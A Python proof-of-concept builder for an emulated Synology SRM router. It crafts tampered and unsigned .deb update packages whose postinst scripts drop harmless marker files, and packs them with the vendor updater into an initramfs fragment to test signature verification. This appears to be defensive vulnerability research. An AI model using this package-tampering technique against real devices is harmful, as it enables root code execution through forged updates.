#!/usr/bin/env python3
"""Build the PoC initramfs fragment for the B02-15 emulation run (host side, stdlib only).

 - Builds tampered / attacker-crafted .deb files from the vendor packages extracted from the
   real firmware (see verify_static.py) and writes them, together with the vendor installer
   binaries, into a newc cpio fragment that is appended to the base SRM initramfs.
 - Nothing here is executed on the host.

usage: build_poc.py <data_dir_from_verify_static> <lab_work_dir_of_codex> <out_dir>
"""
import sys, os, io, gzip, lzma, tarfile, hashlib, time

D, L, OUT = sys.argv[1], sys.argv[2], sys.argv[3]
os.makedirs(OUT, exist_ok=True)
pd = os.path.join(OUT, 'pocdebs')
os.makedirs(pd, exist_ok=True)
stage = os.path.join(OUT, 'stage')
os.makedirs(stage, exist_ok=True)

MARK = 'touch /tmp/POC_MARKER_%s; echo "POC-POSTINST %s ran uid=$(id -u) at $(date)" > /tmp/POC_MARKER_%s; echo "POC-POSTINST %s executed as uid $(id -u)" > /dev/console; exit 0\n'


def parse_ar(d):
    o = 8
    res = []
    while o + 60 <= len(d):
        name = d[o:o + 16].decode('latin1').rstrip().rstrip('/')
        size = int(d[o + 48:o + 58].decode().strip())
        res.append((name, d[o + 60:o + 60 + size]))
        o += 60 + size + (size & 1)
    return res


def build_ar(members):
    out = b'!<arch>\n'
    for name, data in members:
        hdr = '%-16s%-12d%-6d%-6d%-8s%-10d`\n' % (name + '/', 0, 0, 0, '100644', len(data))
        out += hdr.encode() + data + (b'\n' if len(data) & 1 else b'')
    return out


def rewrite_control(orig, extra_postinst):
    """Return a new control.tar.gz with the original entries plus extra lines appended to postinst."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=io.BytesIO(orig), mode='r:*') as src, tarfile.open(fileobj=buf, mode='w:gz', format=tarfile.GNU_FORMAT) as dst:
        for m in src:
            data = src.extractfile(m).read() if m.isfile() else None
            if data is not None and os.path.basename(m.name) == 'postinst' and extra_postinst:
                data = data + extra_postinst.encode()
            ti = tarfile.TarInfo(m.name)
            ti.mode = m.mode
            ti.uid = ti.gid = 0
            ti.uname = ti.gname = 'root'
            ti.mtime = 0
            if m.isdir():
                ti.type = tarfile.DIRTYPE
                dst.addfile(ti)
            elif m.isfile():
                ti.size = len(data)
                dst.addfile(ti, io.BytesIO(data))
            else:
                raise ValueError(m.name)
    return buf.getvalue()


def simple_pkg(pkg, version, postinst, payload_file, payload_text):
    cb = io.BytesIO()
    with tarfile.open(fileobj=cb, mode='w:gz', format=tarfile.GNU_FORMAT) as t:
        for name, data, mode in [('./control', ('Package: %s\nVersion: %s\nSection: main\nPriority: optional\nArchitecture: all\nMaintainer: Synology Inc.\nDescription: Synology small patch library\n' % (pkg, version)).encode(), 0o644),
                                 ('./postinst', postinst.encode(), 0o755)]:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = mode
            t.addfile(ti, io.BytesIO(data))
    db = io.BytesIO()
    with tarfile.open(fileobj=db, mode='w', format=tarfile.GNU_FORMAT) as t:
        for name, data, mode in [('./', b'', 0o755), (payload_file, payload_text.encode(), 0o644)]:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = mode
            if name.endswith('/'):
                ti.type = tarfile.DIRTYPE
                t.addfile(ti)
            else:
                t.addfile(ti, io.BytesIO(data))
    return build_ar([('debian-binary', b'2.0\n'), ('control.tar.gz', cb.getvalue()), ('data.tar.xz', lzma.compress(db.getvalue(), preset=6))])


made = []

# ---- vendor originals (straight from the firmware tar)
orig = {n: open(os.path.join(D, 'pkgs', n), 'rb').read() for n in os.listdir(os.path.join(D, 'pkgs'))}
# 1) vendor-signed original, untouched: selfcheck-cu3
open(os.path.join(pd, 'selfcheck-cu3_5.2-9366-s3_all.deb'), 'wb').write(orig['selfcheck-cu3_5.2-9366-s3_all.deb'])
made.append(('selfcheck-cu3_5.2-9366-s3_all.deb', 'VENDOR ORIGINAL (untouched, _gpgorigin intact)'))

# 2) tampered, original _gpgorigin kept (signature no longer matches the content)
n = 'selfcheck-cu1_5.2-9366-s1_all.deb'
ar = dict(parse_ar(orig[n]))
new = rewrite_control(ar['control.tar.gz'], MARK % ('cu1_keptsig', 'cu1_keepsig', 'cu1_keepsig', 'cu1_keepsig'))
open(os.path.join(pd, n), 'wb').write(build_ar([('debian-binary', ar['debian-binary']), ('control.tar.gz', new), ('data.tar.xz', ar['data.tar.xz']), ('_gpgorigin', ar['_gpgorigin'])]))
made.append((n, 'TAMPERED: postinst appended; vendor _gpgorigin kept (now invalid for the modified content)'))

# 3) tampered, _gpgorigin member removed
n = 'selfcheck-cu2_5.2-9366-s2_all.deb'
ar = dict(parse_ar(orig[n]))
new = rewrite_control(ar['control.tar.gz'], MARK % ('cu2_nosig', 'cu2_nosig', 'cu2_nosig', 'cu2_nosig'))
open(os.path.join(pd, n), 'wb').write(build_ar([('debian-binary', ar['debian-binary']), ('control.tar.gz', new), ('data.tar.xz', ar['data.tar.xz'])]))
made.append((n, 'TAMPERED: postinst appended; _gpgorigin member removed (unsigned)'))

# 4) attacker-built package, payload-style name with the system build number 9366
post = '#!/bin/sh\n' + MARK % ('evil9366', 'evil9366', 'evil9366', 'evil9366')
n = 'evil-cypress-bin_5.2-9366-s3_all.deb'
open(os.path.join(pd, n), 'wb').write(simple_pkg('evil-cypress-bin', '5.2-9366-s3', post, './usr/syno/etc/poc_evil_payload.txt', 'B02-15 PoC payload file (buildnumber 9366)\n'))
made.append((n, 'ATTACKER-BUILT: no signature at all, name carries the system build number 9366'))

# 5) attacker-built package with a build number different from the system's
post = '#!/bin/sh\n' + MARK % ('evil0001', 'evil0001', 'evil0001', 'evil0001')
n = 'poc-cypress-bin_5.2-0001-s3_all.deb'
open(os.path.join(pd, n), 'wb').write(simple_pkg('poc-cypress-bin', '5.2-0001-s3', post, './usr/syno/etc/poc_mismatch_payload.txt', 'B02-15 PoC payload file (buildnumber 0001)\n'))
made.append((n, 'ATTACKER-BUILT: no signature, build number 0001 != system buildnumber 9366'))

with open(os.path.join(OUT, 'poc_debs.txt'), 'w') as f:
    for n, what in made:
        b = open(os.path.join(pd, n), 'rb').read()
        f.write('%s  %s  %d bytes  ar=%s\n    %s\n' % (hashlib.sha256(b).hexdigest(), n, len(b), ','.join(x[0] for x in parse_ar(b)), what))
        print(f.getvalue() if False else '', end='')
print(open(os.path.join(OUT, 'poc_debs.txt')).read())

# ---- newc cpio fragment
ino = [0]


def cpio_add(out, name, mode, data=b'', typ=0o100000, nlink=1):
    ino[0] += 1
    nb = name.encode() + b'\0'
    fields = [ino[0], typ | mode, 0, 0, nlink, 0, len(data), 0, 0, 0, 0, len(nb), 0]
    out.write(b'070701' + b''.join(b'%08x' % (x & 0xffffffff) for x in fields) + nb)
    out.write(b'\0' * ((-(110 + len(nb))) % 4))   # header (110) + name padded to a 4-byte boundary
    out.write(data)
    out.write(b'\0' * ((-len(data)) % 4))


buf = io.BytesIO()
cpio_add(buf, 'lab', 0o755, typ=0o040000)
cpio_add(buf, 'lab/bin', 0o755, typ=0o040000)
cpio_add(buf, 'lab/busybox', 0o755, open(os.path.join(L, 'helpers/lab/busybox'), 'rb').read())
cpio_add(buf, 'lab/overlay.sha256', 0o644, open(os.path.join(L, 'helpers/lab/overlay.sha256'), 'rb').read())
cpio_add(buf, 'lab/init', 0o755, open(os.path.join(OUT, 'guest-init.sh'), 'rb').read())
cpio_add(buf, 'lab/watch', 0o755, open(os.path.join(OUT, 'watch.sh'), 'rb').read())
cpio_add(buf, 'smallupd@te', 0o700, typ=0o040000)
cpio_add(buf, 'smallupd@te/smallupd@ter', 0o755, open(os.path.join(D, 'bin', 'smallupd@ter'), 'rb').read())
cpio_add(buf, 'smallupd@te/configupdate', 0o755, open(os.path.join(D, 'bin', 'configupdate'), 'rb').read())
cpio_add(buf, 'smallupd@te/.CriticalUpdateVersion', 0o644, b'9366\n')   # go-ahead marker written by the device-side updater
cpio_add(buf, 'lab/pocdebs', 0o755, typ=0o040000)   # spare copies for the direct debsig-verify / dpkg tests
for n in sorted(os.listdir(pd)):
    cpio_add(buf, 'smallupd@te/' + n, 0o644, open(os.path.join(pd, n), 'rb').read())
    cpio_add(buf, 'lab/pocdebs/' + n, 0o644, open(os.path.join(pd, n), 'rb').read())
cpio_add(buf, 'TRAILER!!!', 0)
buf.write(b'\0' * ((-buf.tell()) % 512))
frag = os.path.join(OUT, 'poc.cpio.gz')
with open(frag, 'wb') as f:
    f.write(gzip.compress(buf.getvalue(), compresslevel=1, mtime=0))
full = os.path.join(OUT, 'poc_full.cpio.gz')
t0 = time.time()
with open(full, 'wb') as f:
    for part in ('srm.cpio.gz', 'overlay.cpio.gz'):
        with open(os.path.join(L, part), 'rb') as s:
            while True:
                b = s.read(16 << 20)
                if not b:
                    break
                f.write(b)
    f.write(open(frag, 'rb').read())
print('initramfs written:', full, os.path.getsize(full), 'bytes in %.1fs' % (time.time() - t0))
print('sha256(srm.cpio.gz)   ', hashlib.sha256(open(os.path.join(L, 'srm.cpio.gz'), 'rb').read()).hexdigest())
print('sha256(overlay.cpio.gz)', hashlib.sha256(open(os.path.join(L, 'overlay.cpio.gz'), 'rb').read()).hexdigest())
print('sha256(poc.cpio.gz)   ', hashlib.sha256(open(frag, 'rb').read()).hexdigest())
